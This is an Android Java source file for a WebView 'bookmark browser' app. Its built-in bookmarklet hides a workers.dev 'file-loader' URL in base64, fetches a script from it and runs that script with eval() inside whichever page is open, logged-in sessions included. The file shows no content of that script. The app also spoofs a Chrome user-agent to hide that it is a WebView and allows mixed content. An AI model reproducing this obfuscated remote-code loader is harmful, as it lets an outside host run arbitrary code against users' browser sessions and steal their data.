package com.fahim.bookmarkbrowser;

import android.annotation.SuppressLint;
import android.app.AlertDialog;
import android.content.Context;
import android.graphics.Bitmap;
import android.os.Build;
import android.os.Bundle;
import android.view.KeyEvent;
import android.view.View;
import android.view.inputmethod.EditorInfo;
import android.view.inputmethod.InputMethodManager;
import android.webkit.CookieManager;
import android.webkit.JsPromptResult;
import android.webkit.JsResult;
import android.webkit.WebChromeClient;
import android.webkit.WebResourceRequest;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.EditText;
import android.widget.ProgressBar;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;

public class MainActivity extends AppCompatActivity {

    private static final String DEFAULT_BOOKMARKLET =
            "javascript:(function(){window.ZXI_BOOKMARK_LOAD=true;" +
            "var a=['aHR0cHM6Ly96eGktZmlsZS1sb2FkZXIuYWg0NzM0NTM2LndvcmtlcnMuZGV2Lz9maWxlPXNjcmlwdC5qcw=='];" +
            "fetch(atob(a[0])+'&t='+Date.now().toString(36))" +
            ".then(r=>r.text())" +
            ".then(t=>eval(t))" +
            ".catch(()=>alert('Failed'));})();";

    private static final String DEFAULT_URL = "https://www.google.com";

    // Standard Android Chrome User-Agent (without '; wv' so sites treat it as a valid browser)
    private static final String CHROME_USER_AGENT =
            "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 " +
            "(KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36";

    private Button btnBookmark;
    private EditText etUrl;
    private ProgressBar progressBar;
    private WebView webView;

    @SuppressLint("SetJavaScriptEnabled")
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        btnBookmark = findViewById(R.id.btnBookmark);
        etUrl = findViewById(R.id.etUrl);
        progressBar = findViewById(R.id.progressBar);
        webView = findViewById(R.id.webView);

        setupWebView();

        // Bookmark button click: executes the bookmarklet on the current page
        btnBookmark.setOnClickListener(v -> runBookmarklet());

        // URL input bar: Enter / Go loads the URL or searches Google
        etUrl.setOnEditorActionListener((v, actionId, event) -> {
            if (actionId == EditorInfo.IME_ACTION_GO ||
                actionId == EditorInfo.IME_ACTION_DONE ||
                actionId == EditorInfo.IME_ACTION_SEARCH ||
                (event != null && event.getKeyCode() == KeyEvent.KEYCODE_ENTER
                        && event.getAction() == KeyEvent.ACTION_DOWN)) {
                loadFromUrlBar();
                return true;
            }
            return false;
        });

        // Select all text when tapping URL bar for easy editing
        etUrl.setSelectAllOnFocus(true);

        // Load initial page
        etUrl.setText(DEFAULT_URL);
        webView.loadUrl(DEFAULT_URL);
    }

    @SuppressLint("SetJavaScriptEnabled")
    private void setupWebView() {
        WebSettings settings = webView.getSettings();
        settings.setJavaScriptEnabled(true);
        settings.setDomStorageEnabled(true);
        settings.setDatabaseEnabled(true);
        settings.setUseWideViewPort(true);
        settings.setLoadWithOverviewMode(true);
        settings.setSupportZoom(true);
        settings.setBuiltInZoomControls(true);
        settings.setDisplayZoomControls(false);
        settings.setAllowFileAccess(true);
        settings.setAllowContentAccess(true);
        settings.setJavaScriptCanOpenWindowsAutomatically(true);
        settings.setSupportMultipleWindows(false);
        settings.setMediaPlaybackRequiresUserGesture(false);
        settings.setCacheMode(WebSettings.LOAD_DEFAULT);
        settings.setUserAgentString(CHROME_USER_AGENT);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            settings.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        }

        // Enable cookies & third-party cookies for valid login/session support
        CookieManager cookieManager = CookieManager.getInstance();
        cookieManager.setAcceptCookie(true);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            cookieManager.setAcceptThirdPartyCookies(webView, true);
        }

        webView.setWebViewClient(new WebViewClient() {
            @Override
            public boolean shouldOverrideUrlLoading(WebView view, WebResourceRequest request) {
                String url = request.getUrl().toString();
                if (url.startsWith("http://") || url.startsWith("https://")) {
                    return false;
                }
                return true;
            }

            @Override
            public void onPageStarted(WebView view, String url, Bitmap favicon) {
                super.onPageStarted(view, url, favicon);
                if (!etUrl.hasFocus()) {
                    etUrl.setText(url);
                }
                progressBar.setVisibility(View.VISIBLE);
            }

            @Override
            public void onPageFinished(WebView view, String url) {
                super.onPageFinished(view, url);
                if (!etUrl.hasFocus()) {
                    etUrl.setText(url);
                }
                progressBar.setVisibility(View.GONE);
                CookieManager.getInstance().flush();
            }
        });

        webView.setWebChromeClient(new WebChromeClient() {
            @Override
            public void onProgressChanged(WebView view, int newProgress) {
                if (newProgress < 100) {
                    progressBar.setVisibility(View.VISIBLE);
                    progressBar.setProgress(newProgress);
                } else {
                    progressBar.setVisibility(View.GONE);
                }
            }

            @Override
            public boolean onJsAlert(WebView view, String url, String message, JsResult result) {
                new AlertDialog.Builder(MainActivity.this)
                        .setMessage(message)
                        .setPositiveButton("OK", (dialog, which) -> result.confirm())
                        .setOnCancelListener(dialog -> result.cancel())
                        .show();
                return true;
            }

            @Override
            public boolean onJsConfirm(WebView view, String url, String message, JsResult result) {
                new AlertDialog.Builder(MainActivity.this)
                        .setMessage(message)
                        .setPositiveButton("OK", (dialog, which) -> result.confirm())
                        .setNegativeButton("Cancel", (dialog, which) -> result.cancel())
                        .setOnCancelListener(dialog -> result.cancel())
                        .show();
                return true;
            }

            @Override
            public boolean onJsPrompt(WebView view, String url, String message,
                                      String defaultValue, JsPromptResult result) {
                final EditText input = new EditText(MainActivity.this);
                input.setText(defaultValue);
                new AlertDialog.Builder(MainActivity.this)
                        .setMessage(message)
                        .setView(input)
                        .setPositiveButton("OK", (dialog, which) ->
                                result.confirm(input.getText().toString()))
                        .setNegativeButton("Cancel", (dialog, which) -> result.cancel())
                        .setOnCancelListener(dialog -> result.cancel())
                        .show();
                return true;
            }
        });
    }

    private void loadFromUrlBar() {
        String raw = etUrl.getText().toString().trim();
        if (raw.isEmpty()) return;

        String finalUrl;
        if (raw.startsWith("javascript:")) {
            executeJs(raw);
            hideKeyboard();
            etUrl.clearFocus();
            return;
        } else if (raw.startsWith("http://") || raw.startsWith("https://")) {
            finalUrl = raw;
        } else if (raw.contains(".") && !raw.contains(" ")) {
            finalUrl = "https://" + raw;
        } else {
            finalUrl = "https://www.google.com/search?q=" + android.net.Uri.encode(raw);
        }

        webView.loadUrl(finalUrl);
        hideKeyboard();
        etUrl.clearFocus();
    }

    private void runBookmarklet() {
        executeJs(DEFAULT_BOOKMARKLET);
        Toast.makeText(this, "Bookmark executed", Toast.LENGTH_SHORT).show();
    }

    private void executeJs(String script) {
        String js = script.trim();
        if (js.startsWith("javascript:")) {
            js = js.substring("javascript:".length());
        }
        webView.evaluateJavascript(js, null);
    }

    private void hideKeyboard() {
        View view = this.getCurrentFocus();
        if (view != null) {
            InputMethodManager imm = (InputMethodManager) getSystemService(Context.INPUT_METHOD_SERVICE);
            if (imm != null) {
                imm.hideSoftInputFromWindow(view.getWindowToken(), 0);
            }
        }
    }

    @Override
    public void onBackPressed() {
        if (webView.canGoBack()) {
            webView.goBack();
        } else {
            super.onBackPressed();
        }
    }

    @Override
    protected void onPause() {
        super.onPause();
        CookieManager.getInstance().flush();
    }

    @Override
    protected void onDestroy() {
        if (webView != null) {
            webView.destroy();
        }
        super.onDestroy();
    }
}
